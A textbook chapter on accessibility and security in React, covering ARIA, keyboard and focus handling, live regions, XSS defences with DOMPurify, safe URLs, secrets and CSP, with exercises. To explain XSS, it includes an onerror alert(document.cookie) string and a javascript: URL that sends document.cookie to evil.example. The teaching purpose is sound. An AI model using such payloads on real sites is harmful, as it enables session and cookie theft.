# Accessibility & Security in React

:::goals
- Build accessible UIs starting from semantic HTML, then ARIA only where needed
- Label everything, support the keyboard and manage focus (including focus traps)
- Announce dynamic changes with live regions; respect contrast and motion preferences
- Catch issues early with `eslint-plugin-jsx-a11y` and automated checks
- Understand React's auto-escaping and where XSS can still get in
- Sanitize HTML with DOMPurify, block `javascript:` URLs, open links safely
- Keep secrets out of bundles, audit dependencies and apply a Content Security Policy
:::

## Why accessibility (a11y)

:::eli10 Ramps, not just stairs
A building with only stairs works for many people, but not for someone in a wheelchair,
a parent with a stroller, or a delivery person with a heavy trolley. A ramp helps all of
them. Accessible websites are ramps: they help blind users, keyboard users, people with
shaky hands, and also you on a phone in bright sunlight.
:::

Around one in six people live with a significant disability. Accessible apps are also
**legally required** in many places (for example, the European Accessibility Act applies
from June 2025, and ADA cases in the US), and the target standard is usually **WCAG 2.2
level AA**. "a11y" is short for accessibility (a + 11 letters + y).

## Semantic HTML first

:::eli10 Use the right tool from the toolbox
A hammer is for nails. You could hit a nail with a shoe, but it's slower and breaks
things. `<button>` is the tool for clicking; a `<div>` pretending to be a button is the
shoe.
:::

Native elements come with roles, keyboard support and focus **for free**.

```jsx
// Bad: looks like a button, but not focusable, no Enter/Space, not announced
<div className="btn" onClick={save}>Save</div>

// Good: focusable, Enter and Space work, announced as "Save, button"
<button type="button" onClick={save}>Save</button>
```

To make the `div` version equal, you'd need `role="button"`, `tabIndex={0}`, an
`onKeyDown` for Enter and Space, and disabled handling. Just use `<button>`.

| Need | Use | Not |
|---|---|---|
| Action on the page | `<button>` | `<div onClick>`, `<a href="#">` |
| Navigate to another URL | `<a href="...">` / router `<Link>` | `<button onClick={navigate}>` |
| Page regions | `<header>`, `<nav>`, `<main>`, `<aside>`, `<footer>` | `<div className="nav">` |
| Headings | `<h1>`…`<h6>` in order | Bold `<div>` |
| Lists | `<ul>`/`<ol>` + `<li>` | Stacked `<div>`s |
| Tabular data | `<table>` with `<th scope>` | CSS grid of divs |
| Form controls | `<input>`, `<select>`, `<textarea>`, `<fieldset>`/`<legend>` | Custom divs |

:::tip Headings are a map
Screen reader users jump between headings to skim a page. Use one `<h1>` per page and
don't skip levels for styling (`h2` → `h4`). Style with CSS, not by choosing a smaller
heading.
:::

## ARIA basics

:::eli10 Name tags for things that don't have one
ARIA attributes are stickers you put on custom widgets to tell assistive technology
what they are ("this is a tab"), what state they're in ("selected") and what they
control. But a sticker doesn't add behaviour — you still have to make it work.
:::

**First rule of ARIA:** if a native HTML element does the job, use it instead of ARIA.
**No ARIA is better than bad ARIA**: wrong roles make things worse.

ARIA has three kinds of attributes:

- **Roles** — what it is: `role="dialog"`, `"tablist"`, `"tab"`, `"tabpanel"`,
  `"menu"`, `"alert"`, `"status"`, `"switch"`.
- **States** — current condition: `aria-expanded`, `aria-selected`, `aria-checked`,
  `aria-pressed`, `aria-invalid`, `aria-disabled`, `aria-current="page"`.
- **Properties** — relationships and labels: `aria-label`, `aria-labelledby`,
  `aria-describedby`, `aria-controls`, `aria-live`, `aria-hidden`.

```jsx
function DisclosureSection({ title, children }) {
  const [open, setOpen] = useState(false);
  const panelId = useId();
  return (
    <section>
      <h3>
        <button
          aria-expanded={open}
          aria-controls={panelId}
          onClick={() => setOpen(o => !o)}
        >
          {title}
        </button>
      </h3>
      <div id={panelId} hidden={!open}>{children}</div>
    </section>
  );
}
```

:::note ARIA in JSX
ARIA attributes keep their dashed names in JSX (`aria-expanded`, not `ariaExpanded`).
Booleans can be passed directly; React writes `"true"`/`"false"`. Use `useId()` for ids
that link elements, so they're unique and stable across server and client.
:::

## Labels and names

Every interactive element needs an **accessible name**:

```jsx
// Visible label (best)
<label htmlFor="email">Email</label>
<input id="email" type="email" />

// Wrapping label (also fine)
<label>
  Email <input type="email" />
</label>

// Icon-only button: give it a name
<button aria-label="Close dialog" onClick={onClose}>
  <XIcon aria-hidden="true" />
</button>

// Name from another element
<h2 id="billing-title">Billing</h2>
<section aria-labelledby="billing-title">…</section>

// Images
<img src="/chart.png" alt="Revenue grew 20% from March to June" />
<img src="/divider.png" alt="" /> {/* decorative: empty alt */}
```

:::warning Placeholders aren't labels
A placeholder disappears when typing, often has poor contrast, and isn't reliably
announced. Always use a real label (it can be visually hidden with a "sr-only" CSS
class if the design insists).
:::

## Keyboard navigation and focus

:::eli10 Driving without a steering wheel
Some people can't use a mouse. They "drive" the page with Tab, Shift+Tab, Enter, Space,
Escape and arrow keys. Every place a mouse can go, the keyboard must reach too, and you
must always see where you are.
:::

Checklist:

- Everything clickable is reachable with **Tab** in a logical order (follows DOM order).
- **Visible focus**: never `outline: none` without a replacement. Use `:focus-visible`.
- **Enter/Space** activate buttons; **Escape** closes popups; **arrow keys** move inside
  composite widgets (tabs, menus, radio groups, grids).
- Don't use positive `tabIndex` values (`tabIndex={3}`); they break the natural order.
  Use `0` (focusable in order) or `-1` (focusable from code only).
- Provide a **"Skip to main content"** link for keyboard users.

### Roving tabindex for composite widgets

In a tablist, only the **selected** tab is in the Tab order; arrow keys move between
tabs. This completes the Tabs from Chapter 6:

```jsx
function TabList({ tabs, selected, onSelect }) {
  const refs = useRef([]);

  function onKeyDown(e, index) {
    const last = tabs.length - 1;
    let next = null;
    if (e.key === "ArrowRight") next = index === last ? 0 : index + 1;
    if (e.key === "ArrowLeft") next = index === 0 ? last : index - 1;
    if (e.key === "Home") next = 0;
    if (e.key === "End") next = last;
    if (next === null) return;
    e.preventDefault();
    onSelect(tabs[next].id);
    refs.current[next]?.focus();
  }

  return (
    <div role="tablist" aria-label="Account settings">
      {tabs.map((tab, i) => (
        <button
          key={tab.id}
          ref={el => { refs.current[i] = el; }}
          role="tab"
          aria-selected={selected === tab.id}
          tabIndex={selected === tab.id ? 0 : -1}
          onClick={() => onSelect(tab.id)}
          onKeyDown={e => onKeyDown(e, i)}
        >
          {tab.label}
        </button>
      ))}
    </div>
  );
}
```

### Focus management in single-page apps

When content changes without a page load, the browser doesn't move focus. You must:

- After **route changes**, move focus to the new page's `<h1>` (with `tabIndex={-1}`) or
  announce the new title, so screen-reader users know the page changed. Some routers
  help with this; check yours.
- After **deleting** an item, move focus to a sensible neighbour, not into the void.
- After **opening** a popup, move focus into it; after **closing**, return it to the
  trigger.

```jsx
function PageHeading({ children }) {
  const ref = useRef(null);
  const location = useLocation();
  useEffect(() => {
    ref.current?.focus();
  }, [location.pathname]);
  return <h1 ref={ref} tabIndex={-1}>{children}</h1>;
}
```

## Focus traps for modals

Chapter 5 built a modal with a focus trap. The key points again:

1. Prefer native `<dialog>` + `showModal()`: it makes the rest of the page **inert**,
   moves focus inside, and closes on Escape.
2. For custom modals: move focus in, trap Tab/Shift+Tab, close on Escape, restore focus
   on close, mark it `role="dialog" aria-modal="true"` with `aria-labelledby`.
3. Make the background unreachable with the `inert` attribute:

```jsx
// React 19 supports `inert` as a boolean prop
<div inert={isModalOpen}>
  <App />
</div>
{isModalOpen && <Modal />}
```

Libraries such as Radix UI, React Aria and Headless UI handle all of this, including
scroll locking and nested popups.

## Live regions: announcing changes

:::eli10 A school announcement for screen readers
When something changes on the screen in a place you're not looking — "Saved!" or "3
results" — sighted users notice it. A live region is a little speaker that reads such
updates aloud for blind users.
:::

```jsx
// Polite: waits until the screen reader finishes the current sentence
<p role="status" aria-live="polite">{results.length} results found</p>

// Assertive: interrupts — only for urgent errors
<p role="alert">Payment failed. Please try another card.</p>
```

Rules:

- The live region element must **exist in the DOM before** its content changes; render
  it empty first, then fill it. Inserting a brand-new region with text is often not
  announced (except `role="alert"`, which most screen readers do announce on insert).
- Keep messages short; don't announce every keystroke.
- `role="status"` implies polite, `role="alert"` implies assertive.

```jsx
export function SaveStatus({ state }) {
  return (
    <div role="status" aria-live="polite" className="sr-only-when-empty">
      {state === "saving" ? "Saving…" : state === "saved" ? "All changes saved" : ""}
    </div>
  );
}
```

## Color, contrast and motion

- Text contrast at least **4.5:1** (3:1 for large text and UI component boundaries) —
  WCAG AA.
- Don't use **color alone** to convey meaning (error = red **and** an icon/text).
- Respect `prefers-reduced-motion`:

```css
@media (prefers-reduced-motion: reduce) {
  *, *::before, *::after {
    animation-duration: 0.01ms !important;
    transition-duration: 0.01ms !important;
  }
}
```

- Support zoom to 200% and text resizing without content being cut off.
- Touch targets should be at least **24×24 CSS pixels** (WCAG 2.2 AA); 44×44 is a
  comfortable goal.

## Tooling: `eslint-plugin-jsx-a11y` and friends

```bash
npm install -D eslint-plugin-jsx-a11y
```

```js
// eslint.config.js (flat config)
import jsxA11y from "eslint-plugin-jsx-a11y";

export default [
  jsxA11y.flatConfigs.recommended,
  // ...your other configs
];
```

It flags at build time: images without `alt`, `onClick` on non-interactive elements
without keyboard handlers, invalid ARIA attributes, `autoFocus` misuse, anchors without
valid `href`, and more.

Full toolbox:

| Tool | Catches |
|---|---|
| `eslint-plugin-jsx-a11y` | Static JSX mistakes while coding |
| `jest-axe` / `vitest-axe` (Chapter 13) | Rendered DOM issues in tests |
| `@axe-core/playwright`, Lighthouse, axe DevTools | Issues in a real browser, incl. contrast |
| Keyboard-only testing | Focus order, traps, visible focus |
| Screen readers (VoiceOver, NVDA, TalkBack) | The real experience |

:::warning Automated tools find only part of the problems
Automated checkers typically find somewhere around a third to a half of WCAG issues.
They can't tell if alt text is meaningful, if focus order makes sense, or if a flow is
understandable. Test manually with a keyboard and a screen reader for important flows.
:::

## React's auto-escaping

:::eli10 Glass display case
When you put something in a museum glass case, people can look at it but can't touch or
use it. React puts all text you render in a glass case: even if the text contains
`<script>`, it's shown as harmless letters, not run as code.
:::

**XSS (cross-site scripting)** is when an attacker gets their JavaScript to run on your
page, in your users' browsers, where it can steal sessions or act as the user.

React escapes every value rendered in JSX text and attributes:

```jsx
const comment = '<img src=x onerror="alert(document.cookie)">';

export function Comment() {
  return <p>{comment}</p>;
}
```

```text
Rendered as visible text, not as an image:
<img src=x onerror="alert(document.cookie)">
```

React sets `textContent` (and attribute values) through DOM APIs, so the browser never
parses the string as HTML. This removes the most common XSS class **by default**. The
remaining holes are the places where you **opt out** or pass data into dangerous sinks.

## `dangerouslySetInnerHTML` and DOMPurify

Sometimes you must render HTML: CMS content, Markdown output, rich-text email previews.

```jsx
// DANGEROUS if html comes from users or any untrusted source
<div dangerouslySetInnerHTML={{ __html: html }} />
```

The long name is a deliberate warning. Sanitize first with **DOMPurify**, which removes
scripts, event-handler attributes, `javascript:` URLs and other dangerous markup:

```jsx
import DOMPurify from "dompurify";

export function SafeHtml({ html }) {
  const clean = DOMPurify.sanitize(html, {
    USE_PROFILES: { html: true }, // allow normal HTML, no SVG/MathML
  });
  return <div className="prose" dangerouslySetInnerHTML={{ __html: clean }} />;
}
```

:::tip Sanitize as late as possible, on the right side
Sanitize **right before rendering** (or on the server before storing **and** before
serving), and keep DOMPurify updated — new bypasses get fixed in new versions. On the
server, use DOMPurify with a DOM implementation such as `jsdom` (the
`isomorphic-dompurify` package wraps this). Better still: render Markdown with a library
that produces React elements (like `react-markdown`) instead of HTML strings.
:::

Other "HTML sinks" to treat the same way: `element.innerHTML = ...` in refs/effects,
`insertAdjacentHTML`, `document.write`, `new Function(...)`, `eval`, and third-party
widgets that take HTML strings.

## `javascript:` URL injection

React escapes the **text** of attributes, but a URL is still a URL. If users control an
`href`, they can supply `javascript:alert(1)`:

```jsx
// user.website = "javascript:fetch('https://evil.example/?c='+document.cookie)"
<a href={user.website}>My website</a>
```

React has warned about `javascript:` URLs since 16.9, and React 19 **blocks** them in
the attributes it renders (it replaces the URL with one that throws an error instead of
running the code). Don't rely on that alone — validate the protocol yourself, because
the same values may be used in `window.location`, `window.open`, or non-React code.

```jsx
const SAFE_PROTOCOLS = new Set(["http:", "https:", "mailto:"]);

export function safeUrl(input) {
  try {
    const url = new URL(input, window.location.origin);
    return SAFE_PROTOCOLS.has(url.protocol) ? url.href : "#";
  } catch {
    return "#";
  }
}

<a href={safeUrl(user.website)} rel="noopener noreferrer nofollow ugc" target="_blank">
  My website
</a>;
```

Also watch `data:` URLs in `href`/`src` for user content, and `src` on `<iframe>`.

## Safe `target="_blank"`

A page opened with `target="_blank"` used to get access to `window.opener` and could
redirect your tab to a phishing page ("reverse tabnabbing").

```jsx
<a href={externalUrl} target="_blank" rel="noopener noreferrer">
  Open docs
</a>
```

- `noopener` removes `window.opener`. Modern browsers now apply it by default for
  `target="_blank"`, but adding it explicitly is still recommended for clarity and older
  browsers.
- `noreferrer` also hides the referring URL (which might contain tokens or ids).
- For `window.open`, pass `"noopener,noreferrer"` as the features argument.

## Secrets in client bundles

:::eli10 Writing your password on a postcard
Anything you put in front-end code is like writing on a postcard: everyone who handles
it can read it. Minifying it is just bad handwriting — still readable.
:::

**Every** value in client JavaScript is public. Users can open DevTools and read it.

- Build tools inline **public** env variables: `import.meta.env.VITE_*` (Vite),
  `process.env.NEXT_PUBLIC_*` (Next.js). Anything with these prefixes ends up in the
  bundle.
- **Never** put API secret keys, database URLs, private tokens or signing keys there.
- Call third-party APIs that need secrets **from your server** (an API route, a Server
  Action, a backend-for-frontend), which adds the secret server-side.
- Publishable/public keys (Stripe publishable key, Firebase config, Maps keys) are meant
  to be public, but **restrict** them (allowed domains, quotas).
- Also check **source maps** you upload publicly and comments left in code.

```js
// Bad — shipped to every browser
const openai = new OpenAI({ apiKey: import.meta.env.VITE_OPENAI_KEY });

// Good — the browser calls your server; the server holds the key
await fetch("/api/summarize", { method: "POST", body: JSON.stringify({ text }) });
```

:::warning Tokens in localStorage
Any XSS can read `localStorage`. Session tokens are safer in **`HttpOnly`, `Secure`,
`SameSite`** cookies, which JavaScript can't read. If you must keep tokens in JS, keep
them short-lived and in memory, and invest heavily in XSS prevention.
:::

## Dependency audits and supply chain

Most of your bundle is other people's code. Attackers target popular packages
(compromised maintainer accounts, typosquatted names, malicious install scripts).

- Run `npm audit` (or `pnpm audit`, `yarn npm audit`) in CI; use Dependabot or Renovate
  to keep dependencies updated.
- **Commit the lockfile** and install with `npm ci` in CI for reproducible builds.
- Review new dependencies: popularity, maintenance, size, install scripts. Fewer
  dependencies mean fewer risks.
- Consider disabling install scripts by default (`npm config set ignore-scripts true`,
  or pnpm's settings that only allow approved build scripts) and allowing them case by
  case.
- Keep **React and your framework patched**: Server Components and Server Actions run on
  your server, so framework vulnerabilities can be server-side vulnerabilities (Chapter
  11 mentions the critical RSC issue patched in December 2025).

## Content Security Policy (CSP) with React

:::eli10 A guest list for scripts
CSP is a guest list your server gives the browser: "Only run scripts from these
places, and only the inline scripts carrying today's secret stamp." Even if an attacker
sneaks a script into the page, the browser refuses because it's not on the list.
:::

CSP is an HTTP response header that tells the browser which sources of scripts, styles,
images and connections are allowed. It's a **second line of defense** against XSS.

```text
Content-Security-Policy:
  default-src 'self';
  script-src 'self' 'nonce-r4nd0m123' 'strict-dynamic';
  style-src 'self' 'unsafe-inline';
  img-src 'self' data: https://images.example-cdn.com;
  connect-src 'self' https://api.example.com;
  frame-ancestors 'none';
  base-uri 'self';
  object-src 'none'
```

How it fits React apps:

- A production React SPA needs **no `unsafe-eval`** for React itself (some dev tools and
  libraries do; check yours).
- SSR frameworks inject inline bootstrap scripts; allow them with a per-request **nonce**.
  React's streaming APIs accept a `nonce` option, and Next.js can apply a nonce generated
  in middleware/proxy to its scripts.
- Inline `style={{...}}` props are applied through the DOM's style API, which `style-src`
  doesn't block in the same way as `<style>` tags; CSS-in-JS libraries that inject
  `<style>` tags may need a nonce or `'unsafe-inline'` for styles.
- Start with `Content-Security-Policy-Report-Only` and a reporting endpoint to see what
  would break, then enforce.
- `frame-ancestors 'none'` (or `'self'`) prevents clickjacking by stopping other sites
  from framing yours.

:::concept Trusted Types
Chromium-based browsers support **Trusted Types** via CSP
(`require-trusted-types-for 'script'`). The browser then rejects raw strings in DOM XSS
sinks like `innerHTML`; only values created by an approved policy (for example one that
runs DOMPurify) are accepted. It's a strong guard for large apps with many contributors.
:::

## Security checklist for React apps

| Risk | Defense |
|---|---|
| XSS via HTML strings | Avoid `dangerouslySetInnerHTML`; sanitize with DOMPurify |
| XSS via URLs | Allow-list protocols (`http`, `https`, `mailto`) |
| Reverse tabnabbing | `rel="noopener noreferrer"` |
| Leaked secrets | Only public keys in the client; secrets on the server |
| Token theft | `HttpOnly` cookies, short-lived tokens |
| Vulnerable dependencies | Lockfile, `npm audit`, automated updates, review |
| Unauthorized server actions | Validate, authenticate, authorize (Chapter 11) |
| Script injection impact | CSP with nonces, Trusted Types |
| Clickjacking | `frame-ancestors` |

## Practice

:::question Q1. Why is `<div onClick>` worse than `<button>` for an action?
**Answer:** A `div` has no button role (screen readers don't announce it), isn't in the
Tab order, and doesn't respond to Enter or Space. A `<button>` provides all of this
natively. Recreating it needs `role`, `tabIndex`, key handlers and disabled logic.
:::

:::question Q2. What is the first rule of ARIA?
**Answer:** Don't use ARIA if a native HTML element or attribute provides the semantics
and behaviour you need. ARIA only changes what assistive technology is told; it adds no
behaviour, and incorrect ARIA can make an interface less accessible than none.
:::

:::question Q3. Why must a live region exist before its text changes?
**Answer:** Screen readers watch existing live regions for changes. If an element is
inserted already containing text, many screen readers don't treat it as an update and
say nothing (`role="alert"` is the usual exception). Render the empty region first, then
update its content.
:::

:::question Q4. Does React protect you from all XSS?
**Answer:** No. React escapes values in JSX text and attributes, which blocks the most
common injection. You can still be vulnerable through `dangerouslySetInnerHTML` with
unsanitized HTML, user-controlled URLs (older React versions or non-React code with
`javascript:`), direct DOM APIs like `innerHTML` in effects, `eval`, and vulnerable
third-party scripts.
:::

:::question Q5. Why can't you hide an API secret in a React app with environment variables?
**Answer:** Client-side env variables (`VITE_*`, `NEXT_PUBLIC_*`) are inlined into the
JavaScript bundle at build time, which every visitor downloads and can read. Secrets must
live on a server that makes the call on the client's behalf.
:::

:::question Q6. How does a CSP nonce work with server-rendered React?
**Answer:** The server generates a random nonce per response, sends it in the
`Content-Security-Policy` header (`script-src 'nonce-abc'`), and adds the same
`nonce="abc"` attribute to the inline and bootstrap scripts it renders (React's streaming
APIs accept a `nonce` option). The browser runs only scripts carrying the matching nonce,
so injected scripts are blocked.
:::

:::question Q7. What does `rel="noopener noreferrer"` protect against?
**Answer:** `noopener` stops the opened page from accessing `window.opener` and
redirecting your original tab (reverse tabnabbing). `noreferrer` prevents sending the
`Referer` header, hiding the URL the user came from. Modern browsers imply `noopener` for
`target="_blank"`, but writing it explicitly is still good practice.
:::

:::exercise Make a custom checkbox accessible
This custom checkbox works only with a mouse and isn't announced. Fix it without
switching to a native checkbox, then explain why a native one would still be better.

```jsx
function Check({ checked, onChange, label }) {
  return (
    <div className={checked ? "check on" : "check"} onClick={() => onChange(!checked)}>
      {label}
    </div>
  );
}
```

**Solution**

```jsx
function Check({ checked, onChange, label }) {
  function onKeyDown(e) {
    if (e.key === " " || e.key === "Enter") {
      e.preventDefault();
      onChange(!checked);
    }
  }
  return (
    <div
      role="checkbox"
      aria-checked={checked}
      tabIndex={0}
      className={checked ? "check on" : "check"}
      onClick={() => onChange(!checked)}
      onKeyDown={onKeyDown}
    >
      {label}
    </div>
  );
}
```

Why it works: `role="checkbox"` and `aria-checked` give the semantics, `tabIndex={0}`
puts it in the Tab order, and Space toggles it as users expect. A native
`<input type="checkbox">` with a `<label>` would also give form submission, the
`disabled` state, and click-on-label for free, and can be styled with CSS.
:::

:::exercise Render user Markdown-HTML safely
A CMS returns `post.html` that may contain user content. Render it safely, and make all
links open in a new tab with safe `rel` values.

**Solution**

```jsx
import DOMPurify from "dompurify";

DOMPurify.addHook("afterSanitizeAttributes", node => {
  if (node.tagName === "A" && node.getAttribute("href")) {
    node.setAttribute("target", "_blank");
    node.setAttribute("rel", "noopener noreferrer nofollow");
  }
});

export function PostBody({ post }) {
  const clean = DOMPurify.sanitize(post.html, { USE_PROFILES: { html: true } });
  return <article className="prose" dangerouslySetInnerHTML={{ __html: clean }} />;
}
```

Why it works: DOMPurify strips scripts, event-handler attributes and dangerous URLs;
the hook runs after sanitizing and adds safe link attributes. (Register the hook once at
module load, not inside the component.)
:::

:::exercise An accessible "Saved" toast
Build `useAnnouncer()` returning `announce(message)` and an `<Announcer />` element, so
any component can announce messages politely to screen readers.

**Solution**

```jsx
import { useCallback, useState } from "react";

export function useAnnouncer() {
  const [message, setMessage] = useState("");

  const announce = useCallback(text => {
    setMessage("");                         // clear so repeats are announced again
    setTimeout(() => setMessage(text), 50); // then set the new text
  }, []);

  const announcer = (
    <div
      role="status"
      aria-live="polite"
      style={{
        position: "absolute", width: 1, height: 1, overflow: "hidden",
        clip: "rect(0 0 0 0)", whiteSpace: "nowrap",
      }}
    >
      {message}
    </div>
  );

  return { announce, announcer };
}

function Editor() {
  const { announce, announcer } = useAnnouncer();
  async function save() {
    await api.save();
    announce("All changes saved");
  }
  return (
    <>
      <button onClick={save}>Save</button>
      {announcer}
    </>
  );
}
```

Why it works: the live region is always in the DOM (visually hidden but readable).
Clearing and then setting the text makes the same message announce again on repeated
saves. In a larger app, put one announcer in a context provider at the root.
:::

:::remember
- Semantic HTML first; ARIA only to fill gaps, and never wrong ARIA.
- Every control needs an accessible name: labels, `aria-label`, `aria-labelledby`, `alt`.
- Full keyboard support, visible focus, roving tabindex in composite widgets, focus
  management on route changes and popups, `inert` backgrounds.
- Live regions must exist before updates; keep announcements short.
- Lint with `jsx-a11y`, test with axe, and still test with keyboard and screen readers.
- React escapes JSX output; the risks are `dangerouslySetInnerHTML`, URLs, DOM sinks.
- Sanitize HTML with DOMPurify; allow-list URL protocols; `rel="noopener noreferrer"`.
- Nothing in the bundle is secret. Audit dependencies, keep React patched, use CSP.
:::
